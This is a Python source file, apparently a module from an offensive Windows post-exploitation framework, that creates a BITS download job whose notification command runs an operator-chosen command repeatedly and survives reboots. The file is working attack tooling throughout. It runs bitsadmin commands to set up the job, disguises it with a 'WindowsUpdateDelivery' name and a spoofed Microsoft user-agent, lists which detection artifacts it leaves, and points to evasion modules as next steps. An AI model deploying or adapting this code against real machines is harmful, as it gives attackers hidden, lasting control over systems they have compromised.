"""
winxploit.modules.persistence.bitsadmin - BITS Job Persistence
================================================================

Establishes persistence by creating a Background Intelligent Transfer
Service (BITS) job that retries indefinitely.  When the download fails
(or succeeds), BITS can execute a notification command, providing a
persistence mechanism that survives reboots.

**Mechanism**: ``bitsadmin.exe`` creates a persistent download job with a
``/SetNotifyCmdLine`` callback.  BITS jobs are stored in a system database
and persist across reboots.  The job is configured with a long retry
delay and retry count, causing the notification command to be executed
repeatedly.

OPSEC considerations:
    - **HIGH**: BITS jobs are a well-known persistence mechanism.  Jobs are
      stored in a system database (``%ALLUSERSPROFILE%\\Microsoft\\Network\\
      Downloader\\qmgr0.dat`` / ``qmgr1.dat``).  ``Microsoft-Windows-Bits-
      Client/Operational`` Event IDs 3 and 59 record job creation and
      notification command execution.  Process creation is logged via
      Sysmon Event ID 1.
    - EDR products are increasingly monitoring ``bitsadmin.exe`` usage and
      BITS job creation as an indicator of persistence.

Prerequisites:
    - Any user-level session (BITS jobs are per-user by default).
    - Administrator access for SYSTEM-level BITS jobs.

MITRE ATT&CK: T1197 (BITS Jobs)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_BITS_DB_DIR = r"%ALLUSERSPROFILE%\Microsoft\Network\Downloader"


class BITSPersistence(BaseModule):
    """Establish persistence via a BITS (Background Intelligent Transfer) job.

    Creates a BITS download job with a notification command.  The job is
    configured with aggressive retry settings so that the notification
    command fires repeatedly, providing reliable persistence across reboots.

    Workflow:
        1. Verify bitsadmin.exe is available.
        2. Create a BITS download job.
        3. Set the download URL and local path.
        4. Set the notification command line.
        5. Configure retry delay and count.
        6. Resume (activate) the job.
        7. Verify the job was created.
        8. Record artifacts for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/bitsadmin"
    description = (
        "Create a persistent BITS download job with a notification "
        "command that fires on download completion/failure"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1197/",
        "https://docs.microsoft.com/en-us/windows/win32/bits/background-intelligent-transfer-service-portal",
        "https://lolbas-project.github.io/lolbas/Binaries/Bitsadmin/",
    ]
    mitre_attack = ["T1197"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "BITS job entry in qmgr database",
        "Microsoft-Windows-Bits-Client/Operational Event ID 3 (job created)",
        "Microsoft-Windows-Bits-Client/Operational Event ID 59 (notification command)",
        "bitsadmin.exe process creation (Sysmon Event ID 1)",
        "Network connection for download URL",
        "EDR products increasingly flag bitsadmin.exe usage",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _job_created: bool
    _job_name: str

    def __init__(self) -> None:
        self._job_created = False
        self._job_name = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="JOB_NAME",
            description="Name for the BITS job",
            option_type=OptionType.STRING,
            required=True,
            default="WindowsUpdateDelivery",
        )
        self.register_option(
            name="DOWNLOAD_URL",
            description="URL for the BITS download (can be a dummy URL)",
            option_type=OptionType.STRING,
            required=True,
            default="http://127.0.0.1/update.bin",
        )
        self.register_option(
            name="LOCAL_PATH",
            description="Local path for the downloaded file",
            option_type=OptionType.PATH,
            required=True,
            default=r"C:\Windows\Temp\update.bin",
        )
        self.register_option(
            name="COMMAND",
            description="Notification command to execute",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="RETRY_DELAY",
            description="Retry delay in seconds",
            option_type=OptionType.INTEGER,
            required=False,
            default=60,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for BITS job persistence.

        Validates:
            1. Target is Windows.
            2. bitsadmin.exe is available.
            3. BITS service is running.
            4. Job name is not already taken.
        """
        job_name = self.get_option("JOB_NAME")

        try:
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            # bitsadmin
            stdout, _, rc = await self._exec(
                session, "where bitsadmin.exe"
            )
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="bitsadmin.exe not found on target"
                )

            # BITS service
            stdout, _, rc = await self._exec(
                session, "sc query bits 2>nul"
            )
            if rc != 0 or "RUNNING" not in stdout.upper():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.7,
                    details=(
                        "BITS service is not currently running -- "
                        "it may start on demand"
                    ),
                )

            # Check for existing job
            stdout, _, rc = await self._exec(
                session, f'bitsadmin /info "{job_name}" 2>nul'
            )
            if rc == 0 and job_name.lower() in stdout.lower():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"BITS job '{job_name}' already exists -- "
                        "will be replaced"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"BITS persistence available -- bitsadmin.exe present, "
                    f"BITS service running, job name '{job_name}' is free"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Create the BITS job for persistence.

        Steps:
            1. Remove any existing job with the same name.
            2. Create the BITS download job.
            3. Add the download URL and local path.
            4. Set the notification command line.
            5. Configure retry settings.
            6. Resume the job.
            7. Verify the job.
            8. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- BITS Job")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        job_name = self.get_option("JOB_NAME")
        download_url = self.get_option("DOWNLOAD_URL")
        local_path = self.get_option("LOCAL_PATH")
        command = self.get_option("COMMAND")
        retry_delay = self.get_option("RETRY_DELAY") or 60

        # Sanitize user-provided inputs to prevent command injection
        try:
            job_name = sanitize_command_arg(job_name)
            download_url = sanitize_command_arg(download_url)
            local_path = sanitize_command_arg(local_path)
            command = sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input validation failed: {exc}"
            )

        self._job_name = job_name

        output_lines.append(f"[*] Job name       : {job_name}")
        output_lines.append(f"[*] Download URL   : {download_url}")
        output_lines.append(f"[*] Local path     : {local_path}")
        output_lines.append(f"[*] Notify command : {command}")
        output_lines.append(f"[*] Retry delay    : {retry_delay}s")
        output_lines.append("")

        try:
            # Remove existing job if present
            output_lines.append("[*] Checking for existing BITS job ...")
            stdout, _, rc = await self._exec(
                session, f'bitsadmin /info "{job_name}" 2>nul'
            )
            if rc == 0 and job_name.lower() in stdout.lower():
                output_lines.append("[!] Existing job found -- removing ...")
                await self._exec(
                    session, f'bitsadmin /cancel "{job_name}"'
                )
                output_lines.append("[+] Existing job cancelled")
            else:
                output_lines.append("[+] Job name is available")
            output_lines.append("")

            # Create job
            output_lines.append("[*] Creating BITS download job ...")
            stdout, stderr, rc = await self._exec(
                session, f'bitsadmin /create "{job_name}"'
            )
            if rc != 0:
                error_detail = stderr.strip() or stdout.strip()
                return ModuleResult.failure(
                    error=f"BITS job creation failed: {error_detail}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] BITS job '{job_name}' created")

            # Add download file
            output_lines.append("[*] Adding download file ...")
            stdout, stderr, rc = await self._exec(
                session,
                f'bitsadmin /addfile "{job_name}" "{download_url}" "{local_path}"',
            )
            if rc != 0:
                error_detail = stderr.strip() or stdout.strip()
                output_lines.append(
                    f"[!] Failed to add file: {error_detail}"
                )
            else:
                output_lines.append("[+] Download file added")

            # Set notification command
            output_lines.append("[*] Setting notification command ...")
            stdout, stderr, rc = await self._exec(
                session,
                f'bitsadmin /SetNotifyCmdLine "{job_name}" "{command}" ""',
            )
            if rc != 0:
                error_detail = stderr.strip() or stdout.strip()
                return ModuleResult.failure(
                    error=f"Failed to set notification command: {error_detail}",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Notification command set")

            # Set retry delay
            output_lines.append("[*] Configuring retry settings ...")
            await self._exec(
                session,
                f'bitsadmin /SetMinRetryDelay "{job_name}" {retry_delay}',
            )
            # Set no-progress timeout to prevent job expiration
            await self._exec(
                session,
                f'bitsadmin /SetNoProgressTimeout "{job_name}" 0',
            )
            output_lines.append("[+] Retry settings configured")

            # Set custom headers to blend in (optional)
            await self._exec(
                session,
                f'bitsadmin /SetCustomHeaders "{job_name}" '
                f'"User-Agent: Microsoft-Delivery-Optimization/10.0"',
            )

            # Resume (activate) the job
            output_lines.append("[*] Resuming BITS job ...")
            stdout, stderr, rc = await self._exec(
                session, f'bitsadmin /resume "{job_name}"'
            )
            if rc != 0:
                error_detail = stderr.strip() or stdout.strip()
                output_lines.append(
                    f"[!] Resume returned: {error_detail}"
                )
            else:
                output_lines.append("[+] BITS job resumed (active)")

            self._job_created = True
            output_lines.append("")

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type="bits_job",
                    path=f"BITS:{job_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'bitsadmin /cancel "{job_name}"',
                    description=(
                        f"BITS job '{job_name}' with notification "
                        f"command: {command}"
                    ),
                )
            )

            # Verify
            output_lines.append("[*] Verifying BITS job ...")
            stdout, _, rc = await self._exec(
                session, f'bitsadmin /info "{job_name}" /verbose'
            )
            if rc == 0 and stdout.strip():
                output_lines.append("[+] BITS job verified:")
                for line in stdout.strip().splitlines()[:20]:
                    line = line.strip()
                    if line:
                        output_lines.append(f"    {line}")
            else:
                output_lines.append(
                    "[!] Could not verify BITS job"
                )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Job name   : {job_name}")
            output_lines.append(f"    Command    : {command}")
            output_lines.append(f"    Retry      : every {retry_delay}s")
            output_lines.append(f"    Database   : {_BITS_DB_DIR}")
            output_lines.append(f"    Cleanup    : bitsadmin /cancel \"{job_name}\"")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"BITS persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "bits_job",
                "job_name": job_name,
                "download_url": download_url,
                "local_path": local_path,
                "notify_command": command,
                "retry_delay_seconds": retry_delay,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1197"],
            next_recommended=[
                "persistence/scheduled_task",
                "persistence/registry_run",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Cancel the BITS job to undo persistence.

        Returns ``True`` if the job was successfully cancelled.
        """
        if not self._job_created or not self._job_name:
            return True

        try:
            stdout, stderr, rc = await self._exec(
                session, f'bitsadmin /cancel "{self._job_name}"'
            )
            if rc == 0 or "canceled" in (stdout + stderr).lower():
                self._job_created = False
                return True

            # Verify cancellation
            stdout, _, rc = await self._exec(
                session, f'bitsadmin /info "{self._job_name}" 2>nul'
            )
            if rc != 0 or self._job_name.lower() not in stdout.lower():
                self._job_created = False
                return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
